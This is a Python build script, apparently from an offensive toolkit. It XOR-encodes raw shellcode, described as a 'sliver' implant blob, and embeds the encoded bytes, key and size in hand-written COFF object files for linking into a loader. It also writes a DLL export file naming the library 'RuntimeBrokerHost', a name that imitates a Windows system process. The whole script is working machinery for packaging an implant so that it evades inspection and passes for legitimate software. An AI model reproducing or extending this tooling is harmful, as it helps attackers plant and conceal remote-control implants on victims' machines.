#!/usr/bin/env python3
"""make_blob_obj.py — emit a COFF object embedding raw shellcode bytes.

The 25 MB sliver blob is 130 MB of hex literals as C source; cl chokes.
This writes a minimal COFF object directly: one .rdata section containing
the XOR-encoded bytes, one external symbol `g_shellcodeBlob`.

Usage:
    python tools/make_blob_obj.py --in rbh.bin --key payload.key \
        --out src/payload/generated/shellcode_blob.obj
"""

import argparse
import os
import struct
import sys


def parse_args():
    ap = argparse.ArgumentParser()
    ap.add_argument("--in", dest="infile", required=True, help="raw shellcode .bin")
    ap.add_argument("--key", required=True, help="hex text key file")
    ap.add_argument("--out", required=True, help="output .obj path")
    ap.add_argument("--symbol", default="g_shellcodeBlob")
    return ap.parse_args()


def write_coff(objpath, symbol, data, section=".rdata"):
    # Minimal COFF x64 object: 1 section (.rdata, initialized data, read),
    # 2 symbols (section def + external data symbol), no relocations.
    strtab_body = b""
    if len(symbol) > 8:
        strtab_body += symbol.encode() + b"\x00"

    sec_name = section.encode()[1:].ljust(8, b"\x00") if section.startswith(".") else section.encode().ljust(8, b"\x00")

    sec_size = len(data)
    file_hdr_size = 20
    sec_hdr_size = 40
    raw_ptr = file_hdr_size + sec_hdr_size
    sym_table_ptr = raw_ptr + sec_size

    sym_table = bytearray()
    # section symbol: name(8) value(4) section(2) type(2) storage(1) aux(1)
    sym_table += sec_name
    sym_table += struct.pack("<I", 0)          # value
    sym_table += struct.pack("<H", 1)          # section number
    sym_table += struct.pack("<H", 0)          # type
    sym_table += b"\x03"                       # storage class: static
    sym_table += b"\x00"                       # no aux
    # external symbol: long name -> offset into string table
    if len(symbol) <= 8:
        sym_table += symbol.encode().ljust(8, b"\x00")
    else:
        # COFF long-name form: first 4 bytes are ZERO, next 4 = string-table
        # offset. Zero offset means the name is in the string table.
        sym_table += struct.pack("<II", 0, 4)
    sym_table += struct.pack("<I", 0)          # value = section offset 0
    sym_table += struct.pack("<H", 1)          # section number
    sym_table += struct.pack("<H", 0)          # type
    sym_table += b"\x02"                       # storage class: external
    sym_table += b"\x00"                       # no aux
    nsyms = 2

    strtab = struct.pack("<I", 4 + len(strtab_body)) + strtab_body

    # COFF x64 header: Machine(2) NumberOfSections(2) TimeDateStamp(4)
    # PointerToSymbolTable(4) NumberOfSymbols(4) SizeOfOptionalHeader(2)
    # Characteristics(2)
    header = struct.pack("<HHIIIHH", 0x8664, 1, 0, sym_table_ptr, nsyms, 0, 0)


    with open(objpath, "wb") as f:
        f.write(header)          # 20 bytes
        f.write(sec_name)        # 8
        f.write(struct.pack("<IIIIIIHHI",
                            sec_size,   # virtual size
                            0,          # virtual address
                            sec_size,   # raw size
                            raw_ptr,    # raw data ptr
                            0,          # reloc ptr
                            0,          # linenums
                            0,          # num relocs
                            0,          # num linenums
                            0x40300040))  # flags: initialized data, read, 16-byte align
        f.write(data)
        f.write(sym_table)
        f.write(strtab)


def main():
    args = parse_args()
    with open(args.infile, "rb") as f:
        shellcode = f.read()
    if not shellcode:
        sys.exit("[!] empty input")
    if shellcode[:2] == b"MZ":
        sys.exit("[!] input looks like a PE, expected raw shellcode")

    with open(args.key, "r") as f:
        key = bytes.fromhex(f.read().strip())

    blob = bytes(b ^ key[i % len(key)] for i, b in enumerate(shellcode))
    os.makedirs(os.path.dirname(args.out) or ".", exist_ok=True)
    write_coff(args.out, args.symbol, blob)

    key_out = os.path.join(os.path.dirname(args.out), "shellcode_key.obj")
    write_coff(key_out, "g_shellcodeKey", key)
    size_out = os.path.join(os.path.dirname(args.out), "shellcode_size.obj")
    write_coff(size_out, "g_shellcodeSize", struct.pack("<Q", len(shellcode)))

    # ---- payload.def ----
    def_path = os.path.join(os.path.dirname(args.out), "payload.def")
    with open(def_path, "w", newline="\n") as f:
        f.write("LIBRARY RuntimeBrokerHost\nEXPORTS\n    HostStart\n")

    print(f"[+] blob obj: {args.out} ({len(blob)} bytes payload, {os.path.getsize(args.out)} file)")
    print(f"[+] key obj:  {key_out}")
    print(f"[+] size obj: {size_out}")
    print(f"[+] def:      {def_path}")


if __name__ == "__main__":
    main()
